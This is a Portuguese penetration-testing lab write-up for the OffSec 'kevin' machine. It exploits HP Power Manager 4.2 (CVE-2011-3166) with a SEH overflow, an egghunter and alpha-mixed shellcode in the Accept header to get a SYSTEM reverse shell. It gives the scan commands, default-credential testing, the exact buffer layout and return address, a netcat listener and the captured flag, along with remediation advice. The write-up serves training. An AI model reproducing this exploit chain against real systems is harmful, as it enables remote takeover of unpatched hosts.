---
tags: [pentest, ctf, writeup, offsec, hp-power-manager, windows, seh, egghunter]
alvo: "192.168.197.45"
hostname: "kevin"
plataforma: "OffSec PG Practice"
servico: "HP Power Manager 4.2 (GoAhead WebServer)"
cve: "CVE-2011-3166"
nivel: "Medium"
status: "rooted"
data: "2026-09-24"
atacante_ip: "192.168.45.167"
---

# Walkthrough — kevin (192.168.197.45)

> **📁 Artefatos:** ver pasta [`Artefatos/`](Artefatos/) — `hp_egghunter_cve2011_3166.py` (exploit final funcional).

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração Web/Serviço](#fase-2--enumeração-webserviço)
- [Fase 3 — Exploração / Foothold](#fase-3--exploração--foothold)
- [Fase 4 — Pós-exploração](#fase-4--pós-exploração)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon (nmap) → porta 80 (HP Power Manager 4.2 / GoAhead WebServer)
  → Enum web (credenciais padrão admin:admin) → CVE-2011-3166 identificado
    → Exploração (SEH overflow + egghunter → reverse shell) → NT AUTHORITY\SYSTEM
      → Acesso direto como SYSTEM — sem privesc necessária
```

**Resumo executivo:** A máquina kevin expõe o HP Power Manager 4.2 em Windows 7 SP0 x86 sem qualquer patch. O endpoint `/goform/formExportDataLogs` aceita um parâmetro `fileName` sem validar o tamanho, causando stack buffer overflow via SEH. Usando um egghunter no buffer e shellcode alpha-mixed no cabeçalho `Accept`, é possível executar código como `NT AUTHORITY\SYSTEM` sem nenhuma etapa de escalação de privilégios.

---

## Como pensar neste alvo

- **Observação inicial:** nmap revela apenas porta 80 (GoAhead WebServer) e 3389 (RDP) em um Windows 7 SP0 x86. Serviços antigos + Windows sem patches = superfície de ataque de exploits históricos.
- **Restrição:** sem credenciais iniciais; HP Power Manager possui área administrativa protegida. RDP pode ser rota alternativa se houver credenciais.
- **Pergunta ofensiva:** "O HP Power Manager 4.2 tem CVEs públicos com exploit funcional?"
- **Hipótese:** searchsploit e MSF mostram CVE-2009-2685 (formLogin) e CVE-2011-3166 (formExportDataLogs), ambos stack overflow. O 2011 é mais recente e tem módulo MSF com endereço RET de DevManBE.exe (sem ASLR).
- **Teste → resultado:** credenciais `admin:admin` funcionam no painel web. CVE-2011-3166 travou o servidor (BSOD/crash) em testes iniciais porque o shellcode binário continha bytes `&` (0x26) e `=` (0x3d) que cortavam o POST body. Corrigido com egghunter + shellcode alpha-mixed no Accept header.

---

## Conceitos para iniciante total

### SEH (Structured Exception Handling) Overflow

- **O que é:** Mecanismo do Windows para tratar exceções (erros de memória, divisão por zero etc.). Cada thread mantém uma lista encadeada de registros de exceção na pilha. Quando uma exceção ocorre, o Windows percorre essa lista e chama o handler registrado.
- **Por que o bug existe:** Quando um buffer overflow sobrescreve a pilha além do buffer local, ele pode alcançar o registro de exceção armazenado na pilha (estrutura `{NEXT, HANDLER}` de 8 bytes). Se o atacante controla esses bytes e depois provoca uma exceção (ex: acesso a memória inválida), o Windows chama o endereço falso injetado como handler.
- **Efeito prático:** Execução de código arbitrário no contexto do processo vulnerável (aqui, SYSTEM).
- **Analogia:** Imagine que há um "plano B" escrito num papel colado à parede atrás do balcão. O overflow é como empurrar papéis demais e fazer o "plano B" deslizar para fora da parede — o atacante substitui esse papel pelo seu próprio endereço antes que alguém o leia numa emergência.

### Egghunter

- **O que é:** Um shellcode minúsculo (~32 bytes) que percorre toda a memória virtual do processo em busca de um marcador fixo (o "egg", ex: `w00tw00t`). Ao achar o marcador, pula para o payload real que veio logo após.
- **Por que é necessário:** Em alguns overflows, o espaço disponível no buffer sobrescrito é pequeno demais para o shellcode completo (centenas de bytes). O egghunter cabe no espaço pequeno e encontra o payload grande que foi colocado em outra parte da memória (ex: um cabeçalho HTTP).
- **Efeito prático:** Permite explorar overflows com buffers curtos — o shellcode real pode estar em qualquer lugar acessível na memória do processo.
- **Analogia:** É como deixar um pacote num porta-malas enorme e dar só uma chave pequena ao mensageiro. A chave pequena (egghunter) abre o carro, o mensageiro procura a etiqueta `w00t` e entrega o pacote correto (shellcode).

### Alpha-Mixed Encoding (x86/alpha_mixed)

- **O que é:** Encoder MSF que transforma shellcode binário em uma sequência de apenas caracteres alfanuméricos (letras e números).
- **Por que é necessário:** Cabeçalhos HTTP têm restrições de caracteres. Bytes como `\x00`, `\x0a`, `\x0d` e vários símbolos quebram o parsing HTTP. O alpha_mixed garante que o payload passe pelo parser sem ser mutilado.
- **Efeito prático:** O shellcode pode ser colocado em cabeçalhos HTTP (Accept, User-Agent etc.) sem corrupção.
- **Nota:** Requer que o registrador EDI aponte para o início do payload antes da execução (BufferRegister=EDI). O egghunter termina com `jmp edi`, que já coloca EDI no lugar certo.

### pop/pop/ret (POP POP RET)

- **O que é:** Sequência de instruções x86 usada para desviar a execução para o nSEH (campo NEXT do registro de exceção).
- **Como funciona no SEH exploit:** Quando o Windows chama o handler falso (endereço do `pop/pop/ret`), a pilha contém: `[ret_addr_para_windows][pExceptionRecord][pEstablisherFrame]...`. Dois POPs removem os primeiros argumentos, e o `ret` salta para o topo da pilha — que agora contém `pEstablisherFrame`, o endereço da estrutura `{NEXT, HANDLER}` na pilha — ou seja, cai exatamente no nSEH.
- **Por que sem ASLR importa:** ASLR aleatoriza o endereço base de DLLs a cada boot. DevManBE.exe é um executável antigo compilado sem flag `DYNAMICBASE`, então sempre carrega em 0x00400000. O `pop/pop/ret` em 0x004174d5 é sempre válido.

---

## Pré-requisitos

| Item | Valor |
|---|---|
| IP do alvo | `192.168.197.45` |
| IP do atacante (tun0) | `192.168.45.167` |
| Hostname | `kevin` |
| OS | Windows 7 Ultimate N 7600 SP0 x86 (32-bit) |
| Serviço vulnerável | HP Power Manager 4.2 — GoAhead WebServer porta 80 |
| Credenciais web | `admin:admin` |
| CVE | CVE-2011-3166 |
| Ferramentas | `nmap`, `searchsploit`, `msfvenom`, Python 3, `nc` |

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

**Hipótese/Objetivo:** mapear a superfície de ataque.

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.197.45
```

**Saída obtida:**

```
PORT     STATE SERVICE
80/tcp   open  http
3389/tcp open  ms-wbt-server
```

**Decisão tomada:** porta 80 (web) é o vetor principal; RDP como alternativa se houver credenciais.

### Etapa 2 — Versões e scripts

```bash
nmap -p 80,3389 -sC -sV -oN /tmp/nmap_192.168.197.45.txt 192.168.197.45
```

**Saída obtida (trechos relevantes):**

```
80/tcp   open  http    GoAhead WebServer
| http-auth:
|   HTTP/1.0 401 Unauthorized
|_    Basic realm=HP Power Manager
|_http-title: Site doesn't have a title.
3389/tcp open  ms-wbt-server Microsoft Terminal Services
| rdp-ntlm-info:
|   OS: Windows 7 Ultimate N 7600
|   Computer Name: KEVIN
```

**O que observar:**
- `GoAhead WebServer` + `HP Power Manager` → software embarcado antigo, provável CVE público.
- `Windows 7 Ultimate N 7600` = **SP0** (sem service packs) — extremamente desatualizado.
- HTTP 401 com Basic Auth → credenciais padrão prováveis.

---

## Fase 2 — Enumeração Web/Serviço

**Hipótese/Objetivo:** confirmar versão do HP Power Manager e verificar credenciais padrão.

```bash
curl -sI http://192.168.197.45/ | grep -iE "server|www-authenticate"
```

**Saída:**

```
HTTP/1.0 401 Unauthorized
WWW-Authenticate: Basic realm="HP Power Manager"
Server: GoAhead-Webs
```

**Teste de credenciais padrão:**

```bash
curl -s -u admin:admin http://192.168.197.45/ -o /dev/null -w "%{http_code}"
```

Retornou `200` — credenciais `admin:admin` funcionam.

**Busca por CVEs:**

```bash
searchsploit "hp power manager"
```

```
HP Power Manager - 'formLogin' Buffer Overflow (Metasploit)   | windows/remote/18015.rb
HP Power Manager Administration - Buffer Overflow              | windows/remote/10099.py
```

```bash
searchsploit -x windows/remote/18015.rb | grep -E "CVE|formExport|Offset|Ret"
```

Confirmou: CVE-2011-3166 (CVE-2009-3999 no MSF), formExportDataLogs, offset 721, RET `0x004174d5`.

**Decisão tomada:** usar CVE-2011-3166 (formExportDataLogs) — tem módulo MSF com endereço RET verificado em DevManBE.exe.

---

## Fase 3 — Exploração / Foothold

### Identificação do exploit

O módulo MSF `/usr/share/metasploit-framework/modules/exploits/windows/http/hp_power_manager_filename.rb` contém a estrutura exata:

```ruby
'Targets' => [[
  'Windows XP SP3 / Win Server 2003 SP0',
  { 'Ret' => 0x004174d5, 'Offset' => 721 }
]]
# Buffer: rand_text_alpha_upper(721 - hunter.length) + make_nops(30) + hunter
#         -> nSEH em byte 751 + SEH 3 bytes (null-stripped)
```

Endereço `0x004174d5` = `pop esi / pop ebx / ret 10` em `DevManBE.exe`, compilado sem ASLR (sempre em 0x00400000).

### Confirmar que o endpoint existe

```bash
curl -s -u admin:admin -o /dev/null -w "%{http_code}" \
  http://192.168.197.45/goform/formExportDataLogs
```

Retornou resposta (conexão fechada pelo servidor = comportamento esperado do GoAhead ao processar a requisição).

### Execução do exploit

**Listener:**

```bash
nc -lvnp 4449
```

**Exploit** (`Artefatos/hp_egghunter_cve2011_3166.py`):

```bash
python3 Artefatos/hp_egghunter_cve2011_3166.py 192.168.197.45
```

**Estrutura do payload:**

```
POST /goform/formExportDataLogs HTTP/1.0
Accept: w00tw00t[alpha_mixed_shellcode_702_bytes]
Content-Type: application/x-www-form-urlencoded

fileName=[689 alpha][30 NOPs][32 egghunter][\xeb\xc2\x90\x90][\xd5\x74\x41]
          ^--- offset 0                                        ^--- nSEH byte 751
                                                                    ^--- SEH 3 bytes → 0x004174d5
```

- **nSEH** `\xeb\xc2` = JMP SHORT -62 → pousa no NOP sled → desliza até egghunter
- **Egghunter** percorre memória procurando `w00tw00t` → encontra no Accept header → `jmp edi`
- **EDI** aponta para o payload alpha-mixed → shellcode executa → reverse shell

**Saída obtida (listener):**

```
connect to [192.168.45.167] from (UNKNOWN) [192.168.197.45] 49257
Microsoft Windows [Version 6.1.7600]
Copyright (c) 2009 Microsoft Corporation.  All rights reserved.

C:\Windows\system32>whoami
nt authority\system
```

**Decisão tomada:** shell obtida diretamente como SYSTEM → ir direto para leitura de flags.

---

## Fase 4 — Pós-exploração

```
C:\Windows\system32> whoami
nt authority\system

C:\Windows\system32> hostname
kevin

C:\Windows\system32> ipconfig
IPv4 Address: 192.168.197.45
Subnet Mask:  255.255.255.0

C:\Windows\system32> type C:\Users\Administrator\Desktop\proof.txt
4b6878b83c9fef02ce6f4e628baf9650
```

> **proof.txt:** `4b6878b83c9fef02ce6f4e628baf9650`

Nota: `local.txt` não encontrado via `dir C:\Users /s /b | findstr /i local.txt` — a máquina possui apenas a flag de proof (acesso já era SYSTEM).

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| EternalBlue (MS17-010) → BSOD consistente | Win 7 SP0 (7600) — kshellcode do AutoBlue usa offsets do SP1 (7601) | Abandonado; focou em HP Power Manager |
| Exploit CVE-2009-2685 (formLogin) → sem shell | Endereço RET `0x7608BCCF` (JMP ESP em msvcp60.dll) inválido no Win 7 | Mudou para CVE-2011-3166 com DevManBE.exe |
| CVE-2011-3166 com shellcode binário no POST body → crash sem shell | Shellcode continha `&` (0x26) e `=` (0x3d) que truncavam o parsing do parâmetro `fileName` no GoAhead | Usou egghunter (32 bytes, sem chars problemáticos) no buffer + shellcode alpha-mixed no Accept header |
| Shellcode direto após SEH frame (v3-v6) → crash sem shell | Erro no cálculo do offset: nSEH está em byte **751**, não 721 (o `Offset=721` do MSF é input da fórmula `721 - hunter.length = 689`, não o byte offset) | Corrigido usando estrutura exata do módulo MSF |
| Accept header com payload → ECONNRESET no formLogin | GoAhead rejeita cabeçalhos com bytes binários no handler de login | Funciona no formExportDataLogs (parser diferente) |
| Máquina offline após crash | BSOD por EternalBlue e crashes de exploit incorreto | Revertida no portal OffSec PG; exploração retomada |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| CVE-2011-3166 — formExportDataLogs stack overflow | Handler de exportação de logs usa `strcpy`/`sprintf` sem verificar tamanho, copiando o `fileName` (incluído em mensagem de erro) para buffer de pilha fixo | Atualizar para HP Power Manager ≥ 4.3 (patch de 2011); validar tamanho de todos os parâmetros de entrada antes de qualquer cópia para buffer local |
| SYSTEM sem privesc | HP Power Manager roda como serviço do sistema (LocalSystem) — não há separação de privilégios | Executar serviço com conta de serviço de baixo privilégio; aplicar principle of least privilege |
| Credenciais padrão admin:admin | Instalação sem força de troca de senha | Forçar criação de senha forte no primeiro acesso; remover conta admin padrão |

---

## Glossário

- **SEH** — Structured Exception Handling; mecanismo Windows de tratamento de exceções em cadeia na pilha.
- **nSEH** — "next SEH"; primeiro campo (4 bytes) do registro de exceção sobrescrito; contém instrução de desvio (JMP SHORT).
- **SEH handler** — segundo campo (4 bytes) do registro; endereço do handler chamado pelo Windows em caso de exceção.
- **pop/pop/ret** — sequência que consome dois argumentos da pilha e retorna para o endereço do próprio registro SEH (nSEH).
- **Egghunter** — shellcode miniatura (~32 bytes) que varre a memória do processo procurando um marcador (egg) antes do payload real.
- **Alpha-mixed** — encoder MSF (x86/alpha_mixed) que produz shellcode composto apenas de caracteres alfanuméricos.
- **BufferRegister=EDI** — opção do encoder: o shellcode assume que EDI aponta para si mesmo no início da execução (necessário para decodificação interna).
- **ASLR** — Address Space Layout Randomization; aleatoriza endereços de módulos em memória a cada boot.
- **DYNAMICBASE** — flag PE que habilita ASLR para um executável/DLL; ausente em softwares antigos.
- **DevManBE.exe** — binário do HP Power Manager sem ASLR; carrega sempre em 0x00400000.
- **GoAhead WebServer** — servidor HTTP embarcado minimalista usado pelo HP Power Manager.
- **RCE** — Remote Code Execution; execução de código arbitrário no alvo.
- **NT AUTHORITY\SYSTEM** — conta de maior privilégio no Windows (equivalente ao root no Linux).
- **CVE-2011-3166** — identificador público da vulnerabilidade de overflow no HP Power Manager (reportada em 2011, publicada como CVE-2009-3999 no módulo MSF).

---

## Checklist final

- [x] Portas: `nmap -p-` completo antes do scan detalhado
- [x] Cabeçalhos HTTP identificados (GoAhead-Webs, HP Power Manager)
- [x] Credenciais padrão testadas antes de qualquer exploit (admin:admin ✓)
- [x] Versão do serviço confirmada antes de pesquisar CVE
- [x] Endpoint `/goform/formExportDataLogs` confirmado antes do exploit
- [x] Nomes reais dos parâmetros inspecionados no módulo MSF
- [x] Egghunter testado com egg correto (dupla verificação w00tw00t)
- [x] Bad chars verificados no shellcode (incluindo chars de formulário `&`, `=`, `%`)
- [x] Flags localizadas por `dir /s /b` com `findstr`
- [x] Artefato exploit salvo em `Artefatos/`

---

## Cadeia de exploração resumida

```
nmap -p- → portas 80 (GoAhead/HP Power Manager) e 3389 (RDP/Win 7 SP0)
  → nmap -sV → "HP Power Manager" + Windows 7 7600 (SP0)
    → curl -u admin:admin → credenciais padrão funcionam
      → searchsploit → CVE-2011-3166 (formExportDataLogs SEH overflow)
        → análise módulo MSF → offset nSEH=751, RET=0x004174d5 (DevManBE.exe sem ASLR)
          → egghunter (32B) no fileName buffer + alpha_mixed shellcode no Accept header
            → nc -lvnp 4449 → shell como NT AUTHORITY\SYSTEM
              → type C:\Users\Administrator\Desktop\proof.txt → 4b6878b83c9fef02ce6f4e628baf9650
```
